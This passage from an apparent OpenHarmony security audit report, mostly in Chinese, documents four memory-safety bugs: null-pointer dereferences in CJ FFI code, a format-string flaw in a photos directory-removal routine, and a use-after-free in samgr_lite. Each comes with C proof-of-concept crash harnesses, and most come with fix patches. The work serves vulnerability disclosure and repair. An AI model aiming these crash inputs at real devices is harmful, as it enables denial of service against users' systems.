**影响路径**：应用侧 CJ 代码调用 FfiAppAccountAppAccountManagerVerifyCredential / FfiAppAccountAppAccountManagerSetAuthenticatorProperties（appaccount_ffi.cpp:283 等），把 options.parameters / properties 的 CArrParameters 设为 {head=NULL, size>0}；FFI 透传到 SetDataParameters（appaccount_parameter_parse.cpp:162），按 size 循环访问 head->key，首轮即解引用空指针。

### 3. PoC 源代码

```c
/* Malformed-input client for the OpenHarmony os_account CJ FFI parameter parse.
 *
 * Case: osaccount_cj_setdataparameters_null_head (CWE-476)
 * Source: base/account/os_account/frameworks/appaccount/cj/src/appaccount_parameter_parse.cpp:162
 *         void SetDataParameters(CArrParameters parameters, WantParams &wantP)
 *         {
 *             for (int i = 0; i < parameters.size; i++) {
 *                 auto head = parameters.head + i;
 *                 if (head->key == nullptr) { continue; }   // head never checked
 *                 ...
 *         }
 *
 * CArrParameters is a CJ struct {CParameters *head; int64_t size;} filled by
 * the caller. Passing {head=NULL, size>0} makes parameters.head + i a small
 * address and head->key dereferences it. Reachable from two exported entries:
 *   FfiAppAccountAppAccountManagerVerifyCredential       -> ParseContextForVerifyCredential
 *   FfiAppAccountAppAccountManagerSetAuthenticatorProperties -> ParseContextForSetAuthenticatorProperties
 * whose call sites only test size != 0 before calling SetDataParameters.
 *
 * This client dlopens the rebuilt library (the CJ FFI library for os_account
 * is not produced by this tree's build) and calls the harness shim
 * wt_set_data_parameters(head, size), which forwards to OH's real
 * SetDataParameters with a real AAFwk::WantParams.
 *
 *   ./poc_osaccount <libappaccount_parse_rt.so> trigger|control|control0
 *     trigger  : head=NULL, size=1  -> expect SIGSEGV
 *     control  : valid one-element array -> normal return
 *     control0 : head=NULL, size=0  -> loop not entered, normal return
 */
#define _GNU_SOURCE
#include <dlfcn.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>

typedef struct {
    int8_t valueType;
    char *key;
    void *value;
    int64_t size;
} CParametersStub;

int main(int argc, char **argv)
{
    if (argc != 3) {
        fprintf(stderr, "usage: %s <lib.so> trigger|control|control0\n", argv[0]);
        return 2;
    }
    void *lib = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (!lib) {
        fprintf(stderr, "load_error=%s\n", dlerror());
        return 3;
    }
    int (*set_params)(void *, long long) = (int (*)(void *, long long))dlsym(lib, "wt_set_data_parameters");
    if (!set_params) {
        fprintf(stderr, "missing wt_set_data_parameters\n");
        return 4;
    }

    static int32_t ival = 7;
    static CParametersStub one = {0 /* I32_TYPE */, "k", &ival, 0};
    void *head = &one;
    long long size = 1;
    if (!strcmp(argv[2], "trigger")) {
        head = NULL;
    } else if (!strcmp(argv[2], "control0")) {
        head = NULL;
        size = 0;
    }
    printf("case=osaccount_setdataparameters_%s head=%s size=%lld\n", argv[2],
           head ? "valid" : "NULL", size);
    fflush(stdout);

    int rc = set_params(head, size);
    printf("case=osaccount_setdataparameters_%s returned=", argv[2]);
    printf("%d\n", rc);
    return 0;
}

```

**PoC 使用方法**：
['bash tools/harness/repro/osaccount/build.sh', 'bash tools/harness/repro/osaccount/run.sh trigger   # expect SIGSEGV, run_exit=139', 'bash tools/harness/repro/osaccount/run.sh control   # expect returned=0, run_exit=0', 'bash tools/harness/repro/osaccount/run.sh control0  # head=NULL size=0 -> run_exit=0']

### 4. 影响分析

**影响的代码模块**：base/account/os_account

**影响的功能模块**：base/account/os_account · frameworks/appaccount/cj/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 a745d97e0e30 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 4 = 运行实证 1 + 符号探测 3；not_affected 2；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

在 SetDataParameters 入口对 parameters.head 判空（size<=0 或 head==nullptr 直接返回）。三个调用点（ParseContextForVerifyCredential 一处、ParseContextForSetAuthenticatorProperties 两处）也应同步校验，或统一在 CJ FFI 入口层校验。补丁示例见 patch.diff。

**修复补丁**（`patch.diff`）：
```diff
--- a/frameworks/appaccount/cj/src/appaccount_parameter_parse.cpp
+++ b/frameworks/appaccount/cj/src/appaccount_parameter_parse.cpp
@@ -162,6 +162,10 @@
 void SetDataParameters(CArrParameters parameters, WantParams &wantP)
 {
+    // CJ 数组字段由调用方填充：size > 0 而 head 为空时直接返回，避免 parameters.head + i 解引用
+    if (parameters.size <= 0 || parameters.head == nullptr) {
+        return;
+    }
     for (int i = 0; i < parameters.size; i++) {
         auto head = parameters.head + i;
         if (head->key == nullptr) {

```

---

## photos-imageeditor-format-string

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | applications/standard/photos |
| 源码文件 | applications/standard/photos/imageEditor/common/src/main/cpp/sdk/src/Base/file/HmcDir.cpp:78-114（HmcRemoveDirTree；L85-86 造格式串、L96 snprintf 使用、L102 递归） |
| 关键行号 | [78, 114] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-134 |

> 源码片段（`applications/standard/photos/imageEditor/common/src/main/cpp/sdk/src/Base/file/HmcDir.cpp:78-114（HmcRemoveDirTree；L85-86 造格式串、L96 snprintf 使用、L102 递归）` 关键行号 [78, 114]，摘自案例目录 `source_snippet.txt`）：

```c

    return HMC_OK;
}

INT32 HmcRemoveDirTree(const STRING &dir_path)
{
    DIR *dir_info = NULL;
    DIR *dir_temp = NULL;
    dir_info = opendir(dir_path.c_str());
    char dir_name[PATH_MAX];
    char absolutePath[PATH_MAX];
    strncpy(dir_name, dir_path.c_str(), sizeof(dir_name)); dir_name[sizeof(dir_name)-1] = '\0';
    strncat(dir_name, "/%s", sizeof(dir_name) - strlen(dir_name) - 1);

    if (!dir_info) {
        LOGW("Failed to open directory %s, errno %d.", dir_path.c_str(), errno);
        return HMC_ERR;
    }
    struct dirent *dirEntry;
    while ((dirEntry = readdir(dir_info))) {
        if (strcmp(dirEntry->d_name, ".") != 0 && strcmp(dirEntry->d_name, "..") != 0) {
            // 需要获取文件的完整路径
            snprintf(absolutePath, sizeof(absolutePath), dir_name, dirEntry->d_name);
            dir_temp = opendir(absolutePath);
            // 遍历文件夹，需要先删除子目录的全部文件，再删除父目录
            if (dir_temp != NULL) {
                closedir(dir_temp);
                dir_temp = NULL;
                HmcRemoveDirTree(absolutePath);
            } else if (remove(absolutePath)) {
                LOGW("Failed to delete file %s, errno %d.", absolutePath, errno);
                closedir(dir_info);
                return HMC_ERR;
            }
        }
    }
    rmdir(dir_path.c_str());
    closedir(dir_info);
    dirEntry = NULL;
    return HMC_OK;
}

INT32 HmcGetDirContents(const STRING &dir, STRING_LIST &entries)
{
    // Clear container first

```

### 2. 漏洞详细描述

HmcRemoveDirTree 先将 dir_path 拷入 dir_name 并 strncat 上 "/%s"（L85-86），随后在遍历中用 snprintf(absolutePath, sizeof(absolutePath), dir_name, dirEntry->d_name)（L96）——dir_name 成为格式串，路径中的任何 % 都被当作转换说明符解释；唯一的可变参数是 d_name。递归调用（L102）会把 snprintf 产出的 absolutePath 再作为下一轮 dir_path，若子目录名含 % 也会回流进格式串。

**触发条件**：素材 ID（contentId）或素材目录下的子目录名包含 % 格式说明符（如 %p/%s/%n），删除素材时 HmcRemoveDirTree 处理该路径即触发：L96 的 snprintf 按格式串解释路径，产出被重排的 absolutePath；随后 opendir/remove 作用于该异常路径。

**影响路径**：HmcMaterialContent::DeleteDiskFile（sdk/src/Service/Material/Entity/HmcMaterialContent.cpp:441）把 contentId 拼进路径 → HmcRemoveDirTree（L445/L451）；或 L102 递归把子目录名带入下一轮 dir_path

### 3. PoC 源代码

```c
/* Reproduction driver for photos HmcRemoveDirTree format-string defect (CWE-134).
 *
 * Case: photos_imageeditor_format_string
 * Defect: applications/standard/photos imageEditor/common/src/main/cpp/sdk/src/Base/file/HmcDir.cpp
 *   L85: strncpy(dir_name, dir_path.c_str(), ...);       // caller path copied in
 *   L86: strncat(dir_name, "/%s", ...);                   // then "/%s" appended
 *   L96: snprintf(absolutePath, sizeof(absolutePath), dir_name, dirEntry->d_name);
 *        -> any '%' in dir_path is parsed as a conversion specifier; the only
 *           variadic argument is d_name.
 *
 * Same file as tools/harness/repro/photos_fmt/harness.cpp: extracted.inc is the
 * verbatim function (L78-114, gitcode 7.0 == master, byte-identical); shim.h
 * provides STRING/INT32/HMC_*/LOGW stand-ins.
 * Build: bash tools/harness/repro/photos_fmt/build.sh [control]
 */
/* Equivalent ASan harness for photos HmcRemoveDirTree format-string defect (CWE-134).
 *
 * Case: photos_imageeditor_format_string
 * Defect: .../imageEditor/common/src/main/cpp/sdk/src/Base/file/HmcDir.cpp
 *   L85: strncpy(dir_name, dir_path.c_str(), ...);          // caller path copied in
 *   L86: strncat(dir_name, "/%s", ...);                      // then a %s appended
 *   L96: snprintf(absolutePath, sizeof(absolutePath), dir_name, dirEntry->d_name);
 *        ^ dir_name is built from dir_path, so any '%' in the path is parsed as
 *          a conversion specifier; the only variadic argument is d_name.
 *
 * The harness compiles HmcRemoveDirTree verbatim and calls it with directory
 * names that contain format specifiers:
 *   ./repro control    plain name          -> deletes tree, returns 0
 *   ./repro trigger    names with %p / %s / %n -> path is re-interpreted
 */
#include "shim.h"
#include "extracted.inc"

#include <fcntl.h>
#include <vector>

static void write_file(const std::string& p)
{
    int fd = open(p.c_str(), O_CREAT | O_WRONLY, 0644);
    if (fd >= 0) {
        ssize_t n = write(fd, "x", 1);
        (void)n;
        close(fd);
    }
}

static bool exists(const std::string& p)
{
    struct stat st;
    return stat(p.c_str(), &st) == 0;
}

static int run_one(const std::string& root, const std::string& dirname)
{
    std::string d = root + "/" + dirname;
    mkdir(d.c_str(), 0755);
    write_file(d + "/file1");
    mkdir((d + "/sub").c_str(), 0755);
    write_file(d + "/sub/file2");
    fprintf(stderr, "[run] HmcRemoveDirTree('%s')\n", d.c_str());
    fflush(stderr);
    int rc = HmcRemoveDirTree(d);
    fprintf(stderr, "[run] rc=%d, dir_still_exists=%d\n", rc, exists(d) ? 1 : 0);
    fflush(stderr);
    return rc;
}

int main(int argc, char** argv)
{
    const bool control = (argc > 1 && strcmp(argv[1], "control") == 0);
    char root[256];
    snprintf(root, sizeof(root), "/tmp/wt_photos_fmt_%d", (int)getpid());
    mkdir(root, 0755);

    if (control) {
        int rc = run_one(root, "plain_dir");
        fprintf(stderr, "[run] control expect rc=0 and dir removed: rc=%d\n", rc);
    } else {
        fprintf(stderr, "== trigger 1: directory name 'd_%%p' ==\n");
        run_one(root, "d_%p");
        fprintf(stderr, "== trigger 2: directory name 'd_%%s' ==\n");
        run_one(root, "d_%s");
        fprintf(stderr, "== trigger 3: directory name 'd_%%n' ==\n");
        run_one(root, "d_%n");
    }

    /* leave the scratch dir for inspection; it is under /tmp */
    return 0;
}

```

**PoC 使用方法**：
['bash tools/harness/repro/photos_fmt/build.sh          # trigger: d_%p / d_%s / d_%n -> 路径被格式串重排', 'bash tools/harness/repro/photos_fmt/build.sh control  # plain dir -> rc=0, 目录删除']

### 4. 影响分析

**影响的代码模块**：applications/standard/photos

**影响的功能模块**：applications/standard/photos · imageEditor/common/src/main/cpp/sdk/src/Base/file

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v6.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 fdb684d1ea75 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 2 = 运行实证 1 + 符号探测 1；not_affected 4；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

不要构造格式串：删掉 L85-86 的 dir_name 缓冲与 strncat，L96 改为 snprintf(absolutePath, sizeof(absolutePath), "%s/%s", dir_path.c_str(), dirEntry->d_name)（并检查返回值）；这样 dir_path/子目录名中的 % 只作为普通字符。见 cases/photos_imageeditor_format_string/patch.diff（镜像 patches/photos_imageeditor_format_string.patch）。

**修复补丁**（`patch.diff`）：
```diff
--- a/applications/standard/photos/imageEditor/common/src/main/cpp/sdk/src/Base/file/HmcDir.cpp
+++ b/applications/standard/photos/imageEditor/common/src/main/cpp/sdk/src/Base/file/HmcDir.cpp
@@ -80,10 +80,7 @@
     DIR *dir_info = NULL;
     DIR *dir_temp = NULL;
     dir_info = opendir(dir_path.c_str());
-    char dir_name[PATH_MAX];
     char absolutePath[PATH_MAX];
-    strncpy(dir_name, dir_path.c_str(), sizeof(dir_name)); dir_name[sizeof(dir_name)-1] = '\0';
-    strncat(dir_name, "/%s", sizeof(dir_name) - strlen(dir_name) - 1);
 
     if (!dir_info) {
         LOGW("Failed to open directory %s, errno %d.", dir_path.c_str(), errno);
@@ -93,7 +90,8 @@
     while ((dirEntry = readdir(dir_info))) {
         if (strcmp(dirEntry->d_name, ".") != 0 && strcmp(dirEntry->d_name, "..") != 0) {
             // 需要获取文件的完整路径
-            snprintf(absolutePath, sizeof(absolutePath), dir_name, dirEntry->d_name);
+            snprintf(absolutePath, sizeof(absolutePath), "%s/%s",
+                     dir_path.c_str(), dirEntry->d_name);
             dir_temp = opendir(absolutePath);
             // 遍历文件夹，需要先删除子目录的全部文件，再删除父目录
             if (dir_temp != NULL) {

```

---

## rdb_cj_blob_null_head

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/distributeddatamgr/relational_store |
| 源码文件 | frameworks/cj/src/relational_store_utils.cpp:74-80 |
| 关键行号 | [74, 81] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |

> 源码片段（`frameworks/cj/src/relational_store_utils.cpp:74-80` 关键行号 [74, 81]，摘自案例目录 `source_snippet.txt`）：

```c
    }
    return std::char_traits<char>::copy(res, origin.c_str(), len);
}

NativeRdb::ValueObject ValueTypeToValueObjectBlob(const ValueType& value)
{
    std::vector<uint8_t> blob = std::vector<uint8_t>();
    for (int64_t j = 0; j < value.Uint8Array.size; j++) {
        blob.push_back(value.Uint8Array.head[j]);
    }
    return NativeRdb::ValueObject(blob);
}

NativeRdb::ValueObject ValueTypeToValueObjectAsset(const ValueType& value)
{

```

### 2. 漏洞详细描述

CJ FFI 的 blob 值转换在遍历调用方传入的 CArrUI8 时，只以 size 作为循环边界，未检查 head 是否为空。ValueType 的 Uint8Array 字段由调用方填充，传 {head=NULL, size>0} 即在 ValueTypeToValueObjectBlob 内对空指针取下标。

**触发条件**：调用任一含 ValueType 参数的 RdbPredicates FFI 入口，把 value.type 设为 TYPE_BLOB、value.Uint8Array.head 设为 NULL、size 设为正数。控制流进入 ValueTypeToValueObjectBlob 的 for 循环，第一次迭代即对 NULL 取下标。

**影响路径**：应用侧 CJ 代码调用含 ValueType 参数的 RdbPredicates 接口（如 FfiOHOSRelationalStoreEqualTo，relational_store_predicates_ffi.cpp:268），把 value 设为 TYPE_BLOB、Uint8Array{head=NULL, size>0}；透传到 ValueTypeToValueObjectBlob（relational_store_utils.cpp:74）按 size 循环访问 head[i]，首轮即解引用空指针。

### 3. PoC 源代码

```c
/* Malformed-input client for the relational_store CJ predicate ABI.
 *
 * Case: rdb_cj_blob_null_head (CWE-476)
 *
 * The defect is one loop in OH's own source:
 *   relational_store_utils.cpp:74-80
 *   NativeRdb::ValueObject ValueTypeToValueObjectBlob(const ValueType& value)
 *   {
 *       std::vector<uint8_t> blob;
 *       for (int64_t j = 0; j < value.Uint8Array.size; j++) {
 *           blob.push_back(value.Uint8Array.head[j]);   // head never checked
 *       }
 *       ...
 *   }
 *
 * Reachable from at least five CJ FFI entry points that take a caller-supplied
 * ValueType by value (FfiOHOSRelationalStoreEqualTo and friends), which hand it
 * straight to ValueTypeToValueObject.
 *
 * Usage: ./poc_rdb <lib.so> trigger|control
 *   control: head points at real bytes, size=4  -> converts normally
 *   trigger: head is NULL, size=4               -> null dereference in the loop
 *
 * The library is not built in this product; build it first (see build.sh) or
 * point the client at any build that exports FfiOHOSRelationalStoreEqualTo.
 */
#define _GNU_SOURCE
#include <dlfcn.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/* CJ 的 CArrUI8：{ head, size } */
typedef struct {
    uint8_t *head;
    int64_t size;
} CArrUI8;

/* CJ 的 ValueType：首字段是类型标签，其后是联合体。这里只用到 blob 分支。 */
#define TYPE_BLOB 6

typedef struct {
    int32_t type;
    int32_t pad;
    union {
        int32_t i32;
        int64_t i64;
        double dou;
        char *string;
        bool boolean;
        CArrUI8 uint8Array;
        void *asset;
    } u;
} ValueType;

typedef int32_t (*predicate_eq_fn)(int64_t id, const char *field, ValueType value);

int main(int argc, char **argv)
{
    if (argc != 3 || (strcmp(argv[2], "trigger") && strcmp(argv[2], "control"))) {
        fprintf(stderr, "usage: %s <lib.so> trigger|control\n", argv[0]);
        return 2;
    }
    void *lib = dlopen(argv[1], RTLD_LAZY | RTLD_LOCAL);
    if (!lib) {
        fprintf(stderr, "load_error=%s\n", dlerror());
        return 3;
    }
    predicate_eq_fn eq = (predicate_eq_fn)dlsym(lib, "FfiOHOSRelationalStoreEqualTo");
    if (!eq) {
        fprintf(stderr, "missing FfiOHOSRelationalStoreEqualTo\n");
        return 4;
    }

    static uint8_t payload[4] = {0xDE, 0xAD, 0xBE, 0xEF};
    ValueType value;
    memset(&value, 0, sizeof(value));
    value.type = TYPE_BLOB;
    value.u.uint8Array.size = 4;
    value.u.uint8Array.head = strcmp(argv[2], "trigger") ? payload : NULL;

    printf("case=rdb_blob_%s head=%p size=%lld\n", argv[2],
           (void *)value.u.uint8Array.head, (long long)value.u.uint8Array.size);
    fflush(stdout);

    int32_t ret = eq(1, "id", value);
    printf("case=rdb_blob_%s returned %d\n", argv[2], ret);
    return 0;
}

```

**PoC 使用方法**：
依赖与运行参数以本案 PoC 文件注释、README 及验证驱动为准。

未提供经过独立复跑的完整命令时，报告保留为待补充状态。

### 4. 影响分析

**影响的代码模块**：foundation/distributeddatamgr/relational_store

**影响的功能模块**：foundation/distributeddatamgr/relational_store · frameworks/cj/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: ✅ fixed（分支实证：该分支基线已含修复）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 05ef109cf750 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 4 = 运行实证 1 + 符号探测 3；not_affected 1；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

在 ValueTypeToValueObjectBlob 循环前判空：if (value.Uint8Array.size > 0 && value.Uint8Array.head == nullptr) { 返回空 ValueObject 或错误 }。或统一在 FFI 入口处校验 ValueType 的数组字段，与 udmf / ipc / kv 的修法保持一致。

**修复补丁**（`patch.diff`）：
```diff
# 修复建议补丁（rdb_cj_blob_null_head）
# 口径：ValueTypeToValueObjectBlob 循环前对 head 判空；size > 0 且 head 为空时返回空 ValueObject。
#       与 udmf / ipc / kv 的修法一致（入口层判空）。
# 基线：/d/oh_full 对应检出（见 case.json）
# 生成：2026-12-15，由原始源文件机械生成
--- a/foundation/distributeddatamgr/relational_store/frameworks/cj/src/relational_store_utils.cpp
+++ b/foundation/distributeddatamgr/relational_store/frameworks/cj/src/relational_store_utils.cpp
@@ -73,6 +73,10 @@
 
 NativeRdb::ValueObject ValueTypeToValueObjectBlob(const ValueType& value)
 {
+    // CJ 数组字段的 head 由调用方填充：size > 0 而 head 为空时按空值处理，防空指针解引用
+    if (value.Uint8Array.size > 0 && value.Uint8Array.head == nullptr) {
+        return NativeRdb::ValueObject();
+    }
     std::vector<uint8_t> blob = std::vector<uint8_t>();
     for (int64_t j = 0; j < value.Uint8Array.size; j++) {
         blob.push_back(value.Uint8Array.head[j]);

```

---

## samgr-lite-syscap-uaf

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/systemabilitymgr/samgr_lite |
| 源码文件 | samgr_server/source/samgr_server.c:594-645（ParseSysCap） |
| 关键行号 | [637, 640] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-416 |

> 源码片段（`samgr_server/source/samgr_server.c:594-645（ParseSysCap）` 关键行号 [637, 640]，摘自案例目录 `source_snippet.txt`）：

```c
    json = NULL;
    return root;
}

static void ParseSysCap(void)
{
    cJSON *root = GetJsonStream();
    if (root == NULL) {
        HILOG_ERROR(HILOG_MODULE_SAMGR, "ParseSysCap GetJsonStream failed!");
        return;
    }
    cJSON *sysCaps = cJSON_GetObjectItem(root, "systemCapability");
    if (!cJSON_IsArray(sysCaps)) {
        cJSON_Delete(root);
        HILOG_ERROR(HILOG_MODULE_SAMGR, "ParseSysCap format failed!");
        return;
    }
    int32_t size = cJSON_GetArraySize(sysCaps);
    int32_t sysCapNum = 0;
    for (int32_t i = 0; i < size; i++) {
        if (sysCapNum >= MAX_SYSCAP_NUM) {
            HILOG_ERROR(HILOG_MODULE_SAMGR, "ParseSycCapMap system capability exceed");
            break;
        }
        cJSON *item = cJSON_GetArrayItem(sysCaps, i);
        if (!cJSON_IsObject(item)) {
            continue;
        }
        cJSON *name = cJSON_GetObjectItem(item, "name");
        cJSON *isRegister = cJSON_GetObjectItem(item, "register-on-startup");
        if (!cJSON_IsString(name) || !cJSON_IsBool(isRegister)) {
            continue;
        }
        char *nameStr = cJSON_GetStringValue(name);
        if (VECTOR_FindByKey(&(g_server.sysCapabilitys), nameStr) != INVALID_INDEX) {
            HILOG_WARN(HILOG_MODULE_SAMGR, "Duplicate system capability %s register!", nameStr);
            continue;
        }
        SysCapImpl *impl = (SysCapImpl *)SAMGR_Malloc(sizeof(SysCapImpl));
        if (impl == NULL) {
            continue;
        }
        if (strcpy_s(impl->name, sizeof(impl->name), cJSON_GetStringValue(name)) != EC_SUCCESS) {
            SAMGR_Free(impl);
            continue;
        }
        impl->isRegister = cJSON_IsTrue(isRegister);
        if (VECTOR_Add(&(g_server.sysCapabilitys), impl) == INVALID_INDEX) {
            SAMGR_Free(impl);
            HILOG_ERROR(HILOG_MODULE_SAMGR, "system capability %s register failed!", impl->name);
            continue;
        }
        sysCapNum++;
    }
    cJSON_Delete(root);
}

```

### 2. 漏洞详细描述

VECTOR_Add 返回 INVALID_INDEX 错误分支里先 SAMGR_Free(impl) 再在 HILOG_ERROR 中以 impl->name 为 %s 参数——释放后读取（UAF read）。同行上方 633 行的同类分支释放后直接 continue 不触碰 impl，说明 638-639 顺序写反。

**触发条件**：ParseSysCap 遍历 systemCapability 数组，对每个能力分配 SysCapImpl 后 VECTOR_Add；当 VECTOR_Add 返回 INVALID_INDEX（扩容 SAMGR_Malloc 失败或容量溢出）时进入错误分支：SAMGR_Free(impl) 后 HILOG_ERROR 仍读取 impl->name。

**影响路径**：InitializeRegistry → ParseSysCap（samgr_server.c:594-645）

### 3. PoC 源代码

```c
/* Reproduction driver for samgr_lite ParseSysCap free-then-read (CWE-416).
 *
 * Case: samgr_lite_syscap_uaf
 * Defect: systemabilitymgr_samgr_lite samgr_server/source/samgr_server.c:638-639
 *         if (VECTOR_Add(...) == INVALID_INDEX) {
 *             SAMGR_Free(impl);
 *             HILOG_ERROR(..., "system capability %s register failed!", impl->name);  // reads freed impl
 *             continue; }
 *
 * This file is the driver (same as tools/harness/repro/samgr_syscap/harness.c):
 * it includes OH's ParseSysCap body verbatim (parse_syscap_body.inc, lines
 * 594-645 of samgr_server.c) and links OH's own VECTOR code
 * (samgr/source/common.c). cJSON/hilog/securec are shims.
 *
 *   ./build.sh            trigger: inject the allocation failure -> ASan UAF
 *   ./build.sh control    no injection -> registration succeeds, exit 0
 *   (compile: cc -g -O1 -fsanitize=address -I<harness dir> harness.c common.c -o repro)
 */
/* Isolated reproduction of ParseSysCap's free-then-read.
 *
 * Everything that is OpenHarmony code here is verbatim from the tree:
 *   - parse_syscap_body.inc : samgr_server/source/samgr_server.c lines 594-642
 *   - common.c              : samgr/source/common.c (the real VECTOR_* code)
 * The cJSON tree, hilog and securec are test doubles (see cjson_shim.h).
 *
 * The failure branch only runs when VECTOR_Add cannot grow its array, which on
 * a healthy heap needs either 32,764 entries or a failed allocation. The
 * allocator below makes that allocation fail deterministically so the branch is
 * actually executed instead of merely being read.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "common.h"
#include "cjson_shim.h"
#include "memory_adapter.h"
#include "securec.h"

#define MAX_SYSCAP_NUM 512
#define MAX_SYSCAP_NAME_LEN 64
#define EC_SUCCESS 0

typedef struct SysCapImpl SysCapImpl;
struct SysCapImpl {
    char name[MAX_SYSCAP_NAME_LEN + 1];
    BOOL isRegister;
};

static struct {
    Vector sysCapabilitys;
} g_server;

static void *GetSysCapName(const void *element)
{
    return (void *)((const SysCapImpl *)element)->name;
}

/* ---- allocator with deterministic failure injection ---- */
int g_fail_size = -1;
int g_alloc_calls = 0;

void *SAMGR_Malloc(uint32 size)
{
    if (size == 0) {
        return NULL;
    }
    g_alloc_calls++;
    fprintf(stderr, "[alloc] #%d size=%u\n", g_alloc_calls, (unsigned)size);
    if (g_fail_size >= 0 && (int)size == g_fail_size) {
        fprintf(stderr, "[inject] refusing %u-byte allocation (call #%d)\n", size, g_alloc_calls);
        return NULL;
    }
    return malloc(size);
}

void SAMGR_Free(void *buffer)
{
    if (buffer == NULL) {
        return;
    }
    free(buffer);
}

/* ---- the JSON the server would have read from /system/etc/syscap.json ---- */
static CjNode g_reg;
static CjNode g_name = { CJ_STRING, "ohos.test.cap", "name", NULL, NULL };
static CjNode g_reg = { CJ_TRUE, NULL, "register-on-startup", NULL, NULL };
static CjNode g_item = { CJ_OBJECT, NULL, NULL, &g_name, NULL };
static CjNode g_arr = { CJ_ARRAY, NULL, "systemCapability", &g_item, NULL };
static CjNode g_root = { CJ_OBJECT, NULL, NULL, &g_arr, NULL };

static cJSON *GetJsonStream(void)
{
    g_name.next = &g_reg;      /* object members chain through next */
    g_root.child = &g_arr;
    return &g_root;
}

#include "parse_syscap_body.inc"

int main(int argc, char **argv)
{
    int control = (argc > 1 && strcmp(argv[1], "control") == 0);
    g_server.sysCapabilitys = VECTOR_Make((VECTOR_Key)GetSysCapName, (VECTOR_Compare)strcmp);
    /* VECTOR_Add's first growth asks for sizeof(void*) * GROW_STEP; refuse it so
     * the INVALID_INDEX branch runs on the very first capability.
     * control mode: no injection -> VECTOR_Add succeeds, branch never entered. */
    g_fail_size = control ? -1 : (int)(sizeof(void *) * 4);
    fprintf(stderr, "[run] ParseSysCap with growth allocation refused (size=%d)\n", g_fail_size);
    cJSON *dbgRoot = GetJsonStream();
    cJSON *dbgArr = cJSON_GetObjectItem(dbgRoot, "systemCapability");
    fprintf(stderr, "[dbg] root=%p arr=%p isArray=%d size=%d\n",
            (void *)dbgRoot, (void *)dbgArr, cJSON_IsArray(dbgArr),
            dbgArr ? cJSON_GetArraySize(dbgArr) : -1);
    ParseSysCap();
    fprintf(stderr, "[run] returned without a reported error\n");
    return 0;
}

```

**PoC 使用方法**：
['bash tools/harness/repro/samgr_syscap/build.sh      # trigger -> ASan heap-use-after-free', '（在 build.sh 内对照：./repro control -> exit 0）']

### 4. 影响分析

**影响的代码模块**：foundation/systemabilitymgr/samgr_lite

**影响的功能模块**：foundation/systemabilitymgr/samgr_lite · samgr_server/source

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v5.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 560c52f6a1fe 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 6 = 运行实证 1 + 符号探测 5；not_affected 0；unknown 0）

